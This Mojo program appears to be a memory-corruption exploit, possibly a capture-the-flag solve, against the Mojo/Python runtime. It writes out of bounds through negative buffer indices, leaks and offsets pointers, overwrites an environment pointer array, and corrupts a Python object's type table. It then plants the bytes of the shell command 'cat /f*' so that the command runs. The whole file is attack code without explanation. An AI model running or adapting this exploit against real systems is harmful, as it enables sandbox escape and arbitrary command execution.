from std.python import PythonObject
from std.sys._libc import pclose

def main() raises:
    var a: String = "ANCHORZZ"
    var t0 = [a._ptr_or_data]
    var t1 = [a._ptr_or_data]
    var t2 = [a._ptr_or_data]
    var t3 = [a._ptr_or_data]
    var t4 = [a._ptr_or_data]
    var fs = [pclose]
    fs[0] = pclose
    var b: List[UInt8] = [0, 0, 0, 0, 0, 0, 0, 0]
    var il1 = [0]
    var il2 = [0]

    b._data[-24] = b._data[8]
    b._data[-23] = b._data[9]
    b._data[-22] = b._data[10]
    b._data[-21] = b._data[11]
    b._data[-20] = b._data[12]
    b._data[-19] = b._data[13]
    b._data[-18] = b._data[14]
    b._data[-17] = b._data[15]
    fs[0] = pclose
    var fp = t0[0]

    b._data[-8] = fp[9]
    b._data[-7] = fp[10]
    b._data[-6] = fp[11]
    b._data[-5] = fp[12]
    b._data[-4] = fp[13]
    b._data[-3] = fp[14]
    b._data[-2] = fp[15]
    b._data[-1] = fp[16]
    var i1 = il1[0]
    b._data[-16] = fp[22]
    b._data[-15] = fp[23]
    b._data[-14] = fp[24]
    b._data[-13] = fp[25]
    b._data[-12] = fp[26]
    b._data[-11] = fp[27]
    b._data[-10] = fp[28]
    b._data[-9] = fp[29]
    var i2 = il2[0]
    var q = fp + i1 + i2

    b._data[40] = q[0]
    b._data[41] = q[1]
    b._data[42] = q[2]
    b._data[43] = q[3]
    b._data[44] = q[4]
    b._data[45] = q[5]
    b._data[46] = q[6]
    b._data[47] = q[7]
    var lp = t1[0]

    var gp = lp + 1431912
    b._data[32] = gp[0]
    b._data[33] = gp[1]
    b._data[34] = gp[2]
    b._data[35] = gp[3]
    b._data[36] = gp[4]
    b._data[37] = gp[5]
    b._data[38] = gp[6]
    b._data[39] = gp[7]
    var ep = t2[0]
    b._data[24] = ep[0]
    b._data[25] = ep[1]
    b._data[26] = ep[2]
    b._data[27] = ep[3]
    b._data[28] = ep[4]
    b._data[29] = ep[5]
    b._data[30] = ep[6]
    b._data[31] = ep[7]
    var envp = t3[0]
    var envstr: String = "MOJO_PYTHON_LIBRARY=/usr/local/lib/libpython3.14.so.1.0"
    t4[0] = envstr._ptr_or_data
    envp[0] = b._data[16]
    envp[1] = b._data[17]
    envp[2] = b._data[18]
    envp[3] = b._data[19]
    envp[4] = b._data[20]
    envp[5] = b._data[21]
    envp[6] = b._data[22]
    envp[7] = b._data[23]

    var s: PythonObject = "x"
    var c = s.__class__
    var p = c._obj_ptr._unsized_obj_ptr[]
    p[13].object_type = p[-5204].object_type
    s._obj_ptr._unsized_obj_ptr[][0].object_ref_count = 0x2a662f20746163
    for _ in s:
        pass
